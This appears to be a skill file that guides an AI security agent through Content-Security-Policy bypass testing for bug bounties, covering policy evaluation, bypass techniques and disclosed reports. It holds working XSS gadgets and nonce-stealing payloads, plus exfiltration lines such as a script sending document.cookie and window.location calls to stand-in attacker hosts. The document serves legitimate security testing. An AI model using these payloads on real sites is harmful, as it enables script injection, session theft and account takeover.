---
name: csp_bypass
description: Content-Security-Policy bypass — evaluating a policy fast, allow-listed JSONP/AngularJS/CDN hosts, missing base-uri/object-src/form-action, nonce reuse/leak/inheritance, strict-dynamic script gadgets, script-src 'self' with uploads/reflection, dangling markup exfil, meta vs header, report-only, srcdoc/iframe inheritance, policy injection via reflected parameters
---

# CSP Bypass

A CSP is a second line of defence. A "bypass" only matters when you already have an
**injection** (HTML, script-less XSS, DOM sink) that the policy is stopping. The
goal is one of: run script despite the policy, load your script or style, or
**exfiltrate data** without script. A weak CSP with no injection is a hardening
note (informative); a working end-to-end bypass of a strict CSP on top of an
injection turns "blocked HTML injection" (low) into XSS or token theft (high).

Triage rule: never report "weak CSP" alone. Report the injection, the exact
policy, and the working payload in a real browser.

## Attack surface

- Any reflected/stored HTML injection where XSS is blocked: console shows `Refused to execute inline script… violates the following Content Security Policy directive`.
- DOM XSS sinks that still run when script-src is nonce/`strict-dynamic` based (script gadgets).
- The policy itself: reflected in a header (`report-uri`, `nonce`, `frame-ancestors` built from user input), served in `<meta>`, set per route (marketing pages often have a looser policy than the app on the **same origin**: attack the weak route, then pivot).
- Subdomains / sibling apps with their own, looser CSP when the target page allows framing them or shares cookies.
- Allow-listed third-party hosts (CDNs, analytics, widget hosts, cloud buckets) and same-origin endpoints (JSONP, uploads, reflections).

## Detection: evaluate a policy in a minute

```
curl -sI https://target/ | grep -i '^content-security-policy'      # also -report-only
curl -s https://target/ | grep -i '<meta[^>]*content-security-policy'
```

Then walk this table in order (use the **effective** policy: each header and meta
policy is enforced separately, intersection wins; first duplicate directive in one
header wins; `default-src` is a fallback only for directives that are absent).

| Check | Finding |
|---|---|
| `Content-Security-Policy-Report-Only` only | **Not enforced.** Script runs; this is not a bypass. Say "no enforcing CSP" |
| No `script-src` and no `default-src` | no script restriction at all |
| `script-src` has `'unsafe-inline'` and **no** nonce/hash/`strict-dynamic` | inline XSS works (`<img onerror>`) |
| `'unsafe-inline'` with a nonce/hash present | `'unsafe-inline'` is **ignored** by modern browsers (it is a fallback for old ones) |
| `'unsafe-eval'` | eval-based gadgets (Angular, Vue 2 templates, `setTimeout(string)`) usable |
| `*`, `https:`, `http:`, `data:`, `blob:` in script-src | `<script src=data:,alert(1)>`, attacker host, or Blob URL |
| Allow-listed hosts with JSONP / Angular / user content (see below) | load a gadget from an allowed host |
| `'self'` only | find a same-origin script you control: upload, JSONP, reflection, error page, CRLF/path-reflection |
| Nonce-based (`'nonce-…'`) | nonce static/predictable/leaked? any injection point that inherits it? `base-uri` set? |
| `'strict-dynamic'` | host allow-list ignored, **script gadgets** are the path |
| `base-uri` missing | `<base href=//attacker/>` hijacks every relative `<script src>`/link (with nonce: relative script keeps its nonce) |
| `object-src` missing and `default-src` absent | `<object>`/`<embed>` of attacker content (legacy/plugin dependent, weak today; still list) |
| `form-action` missing | `<form action=//attacker>` / `formaction` steals the form, passwords, CSRF tokens |
| `frame-src`/`child-src`/`default-src` allows a user-content host (`*.firebaseapp.com`, `*.github.io`, `*.herokuapp.com`, `*.s3.amazonaws.com`) | attacker page embedded; phishing, redirect, popups (see Tells) |
| `img-src`/`connect-src`/`font-src` open or has an allowed host you can write to | data exfil channel |
| `frame-ancestors`/`report-uri`/`sandbox` appear in a `<meta>` policy | **ignored** in meta; and a meta policy only governs content parsed **after** it |
| `require-trusted-types-for 'script'` | DOM sink payloads need a TT policy bypass (default policy, `trustedTypes.createPolicy` gadget) |

Local CSP Evaluator (Google) is a web tool; do the walk above manually, then
prove by running a payload in the browser tool and reading violations:

```js
// in page via browser_evaluate before triggering the injection
addEventListener('securitypolicyviolation', e => console.log('CSPV', e.violatedDirective, e.blockedURI));
```

## Exploitation and escalation

### 1. Allow-listed hosts (script-src host allow-list, no strict-dynamic)

**JSONP / callback endpoints** on an allowed host: if any endpoint reflects `callback=`
as JavaScript, `<script src="https://allowed/jsonp?callback=alert(document.domain)//">`
runs under the policy. Hunt in the allowed origins' docs and with `…callback=`,
`jsonp=`, `cb=`, `json=`. Use JSONP that allows `[a-zA-Z0-9_.]` plus `(`
(call arbitrary functions with controlled args), then chain gadgets that exist on
the page (`top.opener`, `document.write`). JSONP on the **target's own origin** is the
most common cause of a `'self'` bypass.

**Libraries on allowed CDNs (AngularJS)**: if a host serving `angular.js` is
allowed, load it and use template injection; with no `unsafe-eval` Angular's
`ng-csp` event handlers avoid eval:

```html
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.8.0/angular.min.js"></script>
<div ng-app ng-csp>
  <img src=/ ng-on-error="$event.srcElement.ownerDocument.defaultView.alert(document.domain)">
</div>
```

Same idea via `$event.view`/`ownerDocument.defaultView` to reach `window`
(AngularJS 1.6+ removed the expression sandbox, but `window` is not reachable
directly). Many sites include Angular **without knowing it**: Google reCAPTCHA
(`https://www.google.com/recaptcha/…/main.min.js` ships AngularJS), Piwik PRO,
older widget bundles. Look at every allowed script URL and read its source for
`angular`, `ng-app`, `ng-csp`, Vue, Knockout, Prototype.js, Alpine, jQuery Mobile,
`require.js data-main`.

**CDNs that serve arbitrary user content**: `cdn.jsdelivr.net/gh/<user>/<repo>@<tag>/x.js`,
`unpkg.com/<pkg>`, `cdnjs` (limited), `*.cloudfront.net`, `*.s3.amazonaws.com`,
`*.azurewebsites.net`, `*.herokuapp.com`, `*.firebaseapp.com`, `*.github.io`,
`*.googleapis.com`, `*.gstatic.com`, `*.googleusercontent.com`, Wistia/Typeform/
Intercom-style embeds. If the host is allowed with a wildcard, publish a script
there. Raw GitHub/Gist raw hosts serve `text/plain` + `nosniff`, so they
fail; `raw.githack.com`, `cdn.statically.io`, jsDelivr work.

**Path restrictions are not enforced after redirects and can be confused**: a policy
that allows `https://host/lib/` loads `https://host/lib/../evil.js` only if the
server normalises differently; **double-encoded** `%252f..%252f` was decoded by a
CDN-style host to escape the allowed prefix (see Tells). After a redirect only the host
is re-checked; an open redirect on an allowed host reaches any path/host the redirect
points to when the policy allows the final host or when the browser treats the
redirect as a same-host hop.

### 2. `script-src 'self'`

You need attacker-controlled JavaScript served from the target origin:

- **File upload** that serves `.js`/`text/javascript` (or any MIME if `nosniff` is absent and the browser sniffs; with `nosniff` the MIME must be JS). Avatar/attachment/CDN-signed URLs on the same origin; `Content-Type: text/html` with polyglot is not enough for `<script src>`, it must parse as JS.
- **JSONP / callback / reflection**: any endpoint returning your text with a JS-compatible MIME (`/api/x.js?name=…`, 404 pages with reflected paths, `application/json` is blocked by nosniff; `text/plain` is blocked in strict MIME checking).
- **Service worker script** hosting under the same origin (SW scope rules) and SW has its own CSP from its response headers.
- **CRLF/header injection** (see `header_injection`) to add or remove the CSP.
- **Static assets with a reflected query/path** (`/static/…?v=alert(1)//`) when the file's content echoes the parameter.
- **`<script src=/same/origin/path/with/reflection>`** from a stored comment or a path-parameter echo (route fallbacks that return JSON-in-JS).

### 3. Nonce-based CSP (and `strict-dynamic`)

Nonce policies shift the question to: can I get **a script element with the right nonce**
or make a **trusted script create mine**.

- **Static/reused nonce**: compare the nonce across two requests, across routes, across logout/login, and in cached responses. Same value = copy it into your injected `<script nonce=…>`.
- **Nonce leak**: via CSS attribute selectors on `script[nonce^=a]` (see `css_injection`: `script{display:block}` makes it selectable), via dangling markup that captures the following element, via `Referer`/`Link` headers, via error pages, via `window.name`, via service worker caching.
- **Dangling script src swallows the nonce attribute**: inject `<script src=//attacker/x.js` (unclosed). The parser reads the next tag's attributes into your tag, so the page's own `<script nonce=N …>` that follows lends **its nonce to your attacker script**. Works in Chrome/Firefox unless the nonce is injected after parsing; test it.
- **`<base href>` with a relative nonce script**: when `base-uri` is absent, `<base href=//attacker/>` makes the page's own `<script nonce src="/assets/x.js">` load `//attacker/assets/x.js` with the valid nonce (GitLab #1481207). Check the network tab for relative script URLs and create those paths on your server.
- **Gadgets that copy the nonce**: AngularJS from an allowed origin inside `<iframe srcdoc>` reads `top.document.querySelector('[nonce]').nonce` and creates a script with that nonce:

  ```html
  <iframe srcdoc="<div ng-app ng-csp><script src='https://www.google.com/recaptcha/about/js/main.min.js'></script>
  <img src=x ng-on-error='w=$event.target.ownerDocument;a=w.defaultView.top.document.querySelector(&quot;[nonce]&quot;);b=w.createElement(&quot;script&quot;);b.src=&quot;//ATT/x.js&quot;;b.nonce=a.nonce;w.body.appendChild(b)'>"></iframe>
  ```

  `srcdoc` iframes **inherit** the parent policy and are same-origin: that is a feature here (you can reach `top`).
- **`strict-dynamic`**: the host allow-list and `'self'` are ignored; any script that is trusted (nonce/hash) may create more scripts. Find a **script gadget** in the page's own JS: `$('<div>').append(userHtml)` (jQuery executes injected `<script>` tags: GitLab #1588732), `el.innerHTML` followed by script re-execution, `document.createElement('script').src = data-*`, `import()`, `eval`, `setTimeout(str)`, Angular/Vue/Knockout/Alpine templates reading attributes, JSONP loaders, Google Tag Manager custom HTML tags, `postMessage` handlers that insert HTML, DOM clobbering a config object (`id=config`). Use *Script Gadgets* research (Lekies) as the catalog.
- **Nonce on the wrong element**: nonce on `<script>` only, but also on `<link rel=stylesheet>`/`<style>`; style-only nonce means only CSS injection is available.
- **Injection before a nonced script in a Turbo/pjax/SPA partial**: framework swaps content and re-evaluates scripts using the live nonce; injected `<script>` in a fetched fragment ran with the page nonce in Basecamp's chain (#3981292, via oEmbed + Turbo).
- **Prototype pollution to inject a script `src`/`innerHTML`** into a trusted component (HackerOne/Wistia #986386) then bypass with Angular from the allowed CDN.

### 4. No script: exfiltrate data anyway (CSP rarely blocks these)

When script is truly dead, steal tokens with markup (details in `dangling_markup` and `css_injection`):

- **Navigation is not governed** by CSP (`navigate-to` was never shipped): `window.location='//ATT/?'+data` in a gadget, `<meta http-equiv=refresh content='0;url=//ATT/?…`, `<a href=…>` + click, `<form action>` when `form-action` is absent. `connect-src` blocked `fetch` but `window.location=` worked in H1-415 (#779113).
- **Unclosed `<img src='//ATT/?`**, `<img src="https://allowed-analytics/collect?…&ea=` when `img-src` allows a host that lets **you** read its logs (Google Analytics #199779).
- **`form-action` missing**: place `<form action=//ATT method=post>` before the real form, or `<button formaction=//ATT form=real>`.
- **`<base target=` / `window.name`**: dangling `name`/`target` attribute, read via `window.name` after the victim clicks.
- **Same-origin data-method style handlers**: the page's own click handler can send tokens off-domain (HackerOne `<a href="//ATT" data-method="post">` sent `authenticity_token` to the attacker, #47472, $2,000).
- **CSS exfil** (see `css_injection`) if `style-src` allows inline/your host and `img-src`/`font-src` allow requests.
- **DNS prefetch / `<link rel=prefetch>`** to attacker hostnames carrying data in the subdomain; weakly governed by `default-src`/`connect-src` in Chromium, test against the target browser.

### 5. Iframes, srcdoc, sandbox, meta

- `srcdoc` and `about:blank`/`blob:` documents **inherit** the creator's CSP; `data:` iframes get an opaque origin. Use inheritance to **load an allowed library into a same-origin frame** (Angular trick above) or to escape a sandboxed context.
- `frame-src` allowing a user-content host lets you embed an attacker-controlled page (separate origin: phishing, `top` redirect when `sandbox` lacks `allow-top-navigation-by-user-activation`, popups) but **not** a same-origin XSS (Stripo `*.firebaseapp.com`, #1166766).
- **CSP in `<meta>`**: applies only to content after the tag, ignores `frame-ancestors`/`report-uri`/`sandbox`; an injection placed **before** the meta (or in `<head>` before it) is not governed. A meta tag you inject can only add restrictions, never loosen the real policy.
- **Multiple CSPs** (header + meta, multiple headers) intersect: report-only plus enforcing do not.
- **Policy parsing quirks**: unknown directives are ignored; typos (`script-scr`, `scirpt-src`), a missing semicolon, trailing `,` (a comma separates policies), `'nonce-…'` without quotes, `'self'` vs `self` (unquoted `self` is a host named "self") all silently weaken the policy.

### 6. Policy injection

If a request value ends up inside the CSP **header** (e.g., `report-uri /r?x=<param>`, nonce or `frame-ancestors` built from a parameter):

- Add `;` to start new directives. A directive that is not already present can be introduced: `; script-src-elem 'unsafe-inline'` (Chrome applies `script-src-elem` to `<script>` elements and overrides `script-src` for them even though `script-src` appears earlier).
- Directives already present: the **first** one wins; so inject before the existing one if you control an earlier position, or use the more specific `script-src-elem`/`script-src-attr`/`style-src-elem`/`style-src-attr`/`worker-src`/`connect-src` forms that the original did not define.
- Header splitting/CRLF (see `header_injection`) adds a whole new `Content-Security-Policy` that can only tighten; to loosen remove headers via response splitting/cache poisoning (see `cache_poisoning`: a poisoned cached response without CSP serves to everyone).
- Reflected nonces in the URL/header (nonce is a request value rather than random) = you choose the nonce.

### 7. Chains to higher impact

- **HTML injection + dangling markup + CSS** → CSRF token or API key → forged admin action (see `csrf`).
- **CSP bypass + stored XSS** → account takeover, token creation (GitLab #1481207/#1533976), OAuth app creation.
- **Gadget XSS that creates a token via API** as in Basecamp #3943339 (read CSRF token, call write-token API).
- **Allowed-host takeover**: a dangling allowed domain (`*.cdn.target.com` CNAME to a deleted bucket) is a script-src bypass (see `subdomain_takeover`). Always cross-check each allow-listed host for takeover.

## Bypasses (behavioural differences to test)

- **Browser differences**: Safari/Firefox treat `script-src-elem`, `'unsafe-hashes'`, `strict-dynamic` with allow-list fallbacks, and `javascript:` URLs under `'unsafe-inline'` differently. Test in Chromium and Firefox and name the browser.
- **`strict-dynamic` fallback**: `script-src 'nonce-x' 'strict-dynamic' https: 'unsafe-inline'` is intentionally lax for old browsers; modern ones ignore `https:` and `unsafe-inline`.
- **`unsafe-hashes`**: allows event-handler **attributes** matching a hash; an injected `onclick` with the same attribute value as an existing allowed handler runs.
- **Inline event handlers via `javascript:`**: blocked under no-`unsafe-inline`; allowed `unsafe-inline` allows `javascript:` URLs.
- **`data:` in `object-src`/`script-src`/`frame-src`** and **`blob:`**: common leftovers.
- **Dangling `;` or case**: directive names and keywords are case-insensitive; hosts are not matched by path after redirect.
- **WAF-injected or CDN-injected CSP** differs per route and per user agent; test the **exact** route and browser UA.
- **Service workers and workers** have their own policy: `worker-src`/`script-src` of the worker script, not the page.

## Tooling in Baz's sandbox

- **Read and diff policies**: `curl -sI`, `repeat_request` with different paths/UA; `python3 - <<EOF` to split on `;` and print directives; `jq` for JSON.
- **Browser proof**: Playwright `browser_navigate` to the page with the injection, register the `securitypolicyviolation` listener before the injection fires, and read the console; `browser_evaluate` to inspect `document.querySelector('[nonce]')`.
- **Host an attacker script/page**: `python3 -m http.server 8088 -d /workspace/pocs` (put `x.js` with `fetch('//127.0.0.1:8088/log?'+document.cookie)` or `alert(document.domain)`); `127.0.0.1:8088` is allowed only if the policy permits it, so for host-allow-list bypass use a public https URL: `cloudflared tunnel --url http://localhost:8088`.
- **OOB confirmation** for no-script exfil: `interactsh-client` and `<img src='https://<id>.oast.fun/?` / `<meta refresh>` / `window.location`.
- **Gadget hunting**: download the page's JS (`curl`), `grep -nE "innerHTML|append\(|createElement\('script'|eval\(|new Function|document.write|\.html\(|data-main|ng-|v-html|dangerouslySetInnerHTML"`, and check every allowed host's served script for `ng-app`, `callback=` handling.
- **Allow-list review for takeover**: `dig +short CNAME <host>` for each allowed subdomain (see `subdomain_takeover_verification`).

## Proof standard

- State the **exact CSP** (header and/or meta, enforcing vs report-only) copied from the response, the **injection point**, and the **payload**.
- Show the baseline (payload without the bypass blocked: violation in console) and the bypass (alert of `document.domain`, or your listener receiving data, in a real browser, victim account).
- For nonce/strict-dynamic bypasses show that the nonce is not guessed: the script ran with the page's own nonce via the gadget.
- For exfil: the victim's token on your listener, then its use.
- Name browser and version. Chromium-only bypasses are fine but must say so.

## Triage reality

- **Weak CSP with no injection**: informative/N/A at most programs (some pay as low for `unsafe-inline`+`*` on sensitive apps; it is rare).
- **Injection blocked by CSP**: many programs treat HTML injection that CSP stops as low; a bypass raises to the XSS severity of the context, often high for stored XSS on the main origin.
- **Research-style bypasses submitted to the CSP owner** (e.g., a vendor's bug bounty showing an Angular gadget on an allowed host) may be accepted as defence-in-depth and paid little or nothing; PortSwigger-style reports are explicitly "defence in depth".
- **Policy injection** (user data in the header) is usually medium+ because it removes the policy.
- Do not claim data theft when `connect-src`, `img-src`, `form-action` and navigation all fail; say what exfil channel you proved.

## Tells from disclosed reports

- **Encoded path escapes an allowed prefix (H1-415 CTF, #779113/#776684).** `script-src 'self' https://raw.githack.com/mattboldt/typed.js/master/lib/` was bypassed with `lib%252f..%252f..%252f..%252f..%252f<attacker>/playground/master/g2.js`, because the host decoded the path; `connect-src` was blocked by `default-src` but `window.location='//OAST'` still exfiltrated.
- **Angular on an allowed CDN bypasses a strict policy (HackerOne #986386, $500).** A prototype-pollution gadget (`?__proto__.innerHTML=…`) gave HTML injection; the CSP allowed `*.cloudflare.com`, so an `<iframe srcdoc>` loading AngularJS 1.8.0 with `ng-csp` and `<img ng-on-error=…>` ran script.
- **reCAPTCHA hosts AngularJS (PortSwigger #2279346).** `https://www.google.com/recaptcha/about/js/main.min.js` plus `ng-on-error` runs script, and under a nonce policy the Angular handler copied `document.querySelector('[nonce]').nonce` onto a new script element to load an external file. Submitted to the vendor as defence in depth, no bounty shown.
- **`<base>` hijack of relative nonced scripts (GitLab #1481207).** HTML injection in Markdown with a surviving `<base href=//attacker>` made the page's own `/assets/webpack/*.chunk.js` load from the attacker with a valid nonce: stored XSS despite `strict-dynamic`.
- **`strict-dynamic` plus a jQuery gadget (GitLab #1588732).** `$('<ul>').append(html)` from an unescaped deploy-key title executes injected `<script>`, which a nonce+`strict-dynamic` policy trusts; the CSP did not stop it. Look for `.append(`/`.html(` with user data.
- **Free hosting on an allowed wildcard (Stripo, #1166766).** `frame-src … *.firebaseapp.com` let an attacker host a page and embed it in the editor for forced redirects/popups; script-src was a separate (unsafe-inline) story. Allowed hosting wildcards are a standard finding class.
- **Analytics host in `img-src` is an exfil channel (HackerOne #199779).** `img-src www.google-analytics.com` + an unclosed `<img src='…/collect?…&ea=` stores the page's CSRF token in the attacker's own GA property; low, but accepted as an exfil route.
- **Same-origin handler sends the CSRF token off-domain (HackerOne #47472, $2,000).** With a strict CSP blocking script, a `<a data-method=post href=//attacker>` click handler POSTed `authenticity_token` to the attacker; the fix is to restrict such handlers to same origin. Read the site's own click/submit handlers before concluding that CSP stops all exfil.
- **CSP blocked the XSS; HTML injection still reported (Coinbase #315865, Basecamp #1010132).** A logo URL broke out into a `<style>` tag and stayed CSS-only because of the CSP; a search reflection on hey.com showed the script blocked and only speculated about a host-allow-list bypass, with no working payload, which is not enough for triage.
- **Basecamp chain defeating a CSP nonce (#3981292, #3943339).** oEmbed option injection and Turbo pagination loaded attacker HTML into an authenticated page, whose scripts ran with the live nonce, then created a write token via the API; the root causes were a broken "embed host only" check and an unattached Active Storage blob served as HTML (`text/html;charset=utf-8` bypasses the exact-match `text/html` binary check).
